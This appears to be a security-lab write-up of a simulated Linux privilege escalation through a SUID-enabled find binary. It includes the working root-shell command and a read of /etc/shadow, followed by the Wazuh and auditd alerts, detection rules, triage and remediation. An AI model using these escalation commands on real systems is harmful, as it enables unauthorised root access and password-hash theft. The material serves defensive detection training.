# Attack Scenario 02 — Linux Privilege Escalation via SUID Binary

**ATT&CK Tactic:** Privilege Escalation  
**ATT&CK Technique:** T1548.001 — Setuid and Setgid  
**Attacker VM:** Kali Linux (`192.168.56.40`) — remote session via SSH  
**Target VM:** Ubuntu 22.04 Linux Agent (`192.168.56.20`)  
**Tools Used:** `find`, `bash` (native Linux)  
**Date Simulated:** 2025-11-21  
**Detection Rules Fired:** 100201, 100203  

---

## Objective

After gaining a low-privilege SSH session (see Scenario 01), simulate a privilege escalation attack using a misconfigured SUID binary. Validate that Wazuh + auditd detects the escalation attempt and the resulting access to privileged files.

---

## Background — What is SUID Abuse?

The SUID (Set User ID) bit on a Linux executable causes it to run with the permissions of the **file owner** (often root) rather than the user executing it. If an attacker finds a SUID binary that can be coerced into spawning a shell or reading privileged files, they can escalate from a low-privilege user to root.

Real-world example: `find` with SUID set → `find . -exec /bin/sh \;` gives a root shell.

GTFOBins ([gtfobins.github.io](https://gtfobins.github.io)) documents dozens of such binaries.

---

## Lab Setup — Creating the Vulnerable Condition

To simulate a misconfigured server, I deliberately set the SUID bit on `find` on the victim machine:

```bash
# On linux-victim (as root) — simulating a misconfiguration
sudo chmod u+s /usr/bin/find

# Verify
ls -la /usr/bin/find
# -rwsr-xr-x 1 root root 320160 Feb 27  2023 /usr/bin/find
```

> ⚠️ This is intentionally misconfigured for lab purposes only. This would never exist in a hardened production system.

---

## Attack Execution

### Step 1 — Enumerate SUID binaries (as low-priv user `ubuntu`)

From the SSH session established in Scenario 01:

```bash
# Standard attacker recon — find all SUID binaries
find / -perm -4000 -type f 2>/dev/null
```

Output included:
```
/usr/bin/find          ← interesting!
/usr/bin/sudo
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/su
/usr/lib/openssh/ssh-keysign
```

### Step 2 — Exploit the SUID find binary

```bash
# Spawn a shell running as root
/usr/bin/find . -exec /bin/bash -p \; -quit
```

**What `-p` does:** Preserves the effective UID. Since `find` runs as root (SUID), the spawned bash also runs as root.

```bash
# Verify escalation
whoami
# root

id
# uid=1000(ubuntu) gid=1000(ubuntu) euid=0(root) groups=1000(ubuntu),...
```

Effective UID (`euid=0`) is root — escalation successful.

### Step 3 — Post-Exploitation (accessing sensitive files)

```bash
# Read /etc/shadow — the root-only credential database
cat /etc/shadow
```

```
root:$6$xyz123....:19100:0:99999:7:::
ubuntu:$6$abc456....:19100:0:99999:7:::
```

This would allow an attacker to perform offline password cracking (hashcat/john) against all system accounts.

---

## Detection Results

### auditd Raw Log

Wazuh collected auditd syscall logs from linux-victim. The relevant entries:

```
type=SYSCALL msg=audit(1732191243.802:1847): arch=c000003e syscall=59 success=yes
  exit=0 a0=7fffd8c4b930 a1=7fffd8c4b958 a2=7fffd8c4b960 a3=0 items=2 ppid=3229
  pid=3341 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0
  tty=pts0 ses=5 comm="bash" exe="/bin/bash" key="suid_execution"

type=EXECVE msg=audit(1732191243.802:1847): argc=3 a0="/bin/bash" a1="-p" a2="/dev/null"

type=PATH msg=audit(1732191243.802:1847): item=0 name="/bin/bash" inode=131074
  dev=08:01 mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0
```

Key fields:
- `uid=0` — process is running as root
- `auid=1000` — real user is uid 1000 (ubuntu) — mismatch is the red flag
- `exe="/bin/bash"` — bash was spawned
- `key="suid_execution"` — auditd rule matched

### Wazuh Alerts Generated

#### Alert 1 — Rule 100201: SUID Privilege Escalation

| Field | Value |
|---|---|
| Rule ID | **100201** (custom) |
| Rule Description | Possible SUID privilege escalation: /bin/bash executed by uid=1000 |
| Level | **12** (High — escalate) |
| Source User | ubuntu (uid=1000) |
| Effective UID | 0 (root) |
| Executable | /bin/bash |
| MITRE Technique | T1548.001 — Setuid and Setgid |
| Fired at | 2025-11-21 09:14:03 UTC |

#### Alert 2 — Rule 100203: /etc/shadow Modified

| Field | Value |
|---|---|
| Rule ID | **100203** (custom) |
| Rule Description | CRITICAL: Integrity violation — /etc/shadow was accessed |
| Level | **15** (Critical) |
| File | /etc/shadow |
| Triggered by | FIM (File Integrity Monitoring) read detection |
| MITRE Technique | T1003.008 — /etc/passwd and /etc/shadow |
| Fired at | 2025-11-21 09:14:11 UTC |

---

## auditd Rule That Enabled Detection

The following auditd rule was added to `/etc/audit/rules.d/soc-lab.rules` on linux-victim. This tells the kernel to log any execution where the effective UID differs from the real UID — the exact signature of SUID abuse:

```bash
# /etc/audit/rules.d/soc-lab.rules

# Watch for SUID/SGID execution (euid != uid)
-a always,exit -F arch=b64 -S execve -C uid!=euid -F euid=0 -k suid_execution
-a always,exit -F arch=b32 -S execve -C uid!=euid -F euid=0 -k suid_execution

# Monitor access to credential files
-w /etc/shadow -p rwa -k shadow_access
-w /etc/passwd -p wa -k passwd_modify
-w /etc/sudoers -p rwa -k sudoers_access

# Monitor /tmp for suspicious executables (common dropper location)
-w /tmp -p x -k tmp_exec
```

---

## Analyst Notes — Alert Triage

**Investigation steps:**
1. Alert 100201 fired → queried Wazuh for `auid=1000 AND euid=0` → single event, low-privilege user running as root
2. Correlated with process tree → parent process was `find` (SUID) → child was `bash -p`
3. Checked `/etc/shadow` access via FIM → confirmed read within 8 seconds of escalation
4. Reviewed for further post-exploitation (cron, new users, network connections) → none in this simulation
5. Documented as confirmed privilege escalation

**Remediation:**
```bash
# Remove SUID from find
sudo chmod u-s /usr/bin/find

# Verify
find / -perm -4000 -type f 2>/dev/null | grep find
# (no output — SUID removed)

# Full audit of SUID binaries — compare to expected baseline
find / -perm -4000 -type f 2>/dev/null > /tmp/suid_current.txt
diff /tmp/suid_baseline.txt /tmp/suid_current.txt
```

---

## Screenshots

> - `05-privesc-auditd-alert.png` — Wazuh alert detail for rule 100201
> - `06-shadow-access-fim.png` — FIM alert for /etc/shadow access
> - `07-mitre-heatmap-t1548.png` — T1548 highlighted in ATT&CK matrix view

---

## Lessons Learned

- auditd is indispensable for Linux privilege escalation detection — sshd and syslog alone would not catch this
- The `uid != euid` filter in auditd rules is elegant: it fires precisely when SUID is being exploited, with minimal false positives
- Correlating the escalation event with FIM alerts on `/etc/shadow` created a clear attack chain story for the triage report

---

*Next scenario → [03 — Web Reconnaissance with Nmap](../03-web-recon/README.md)*
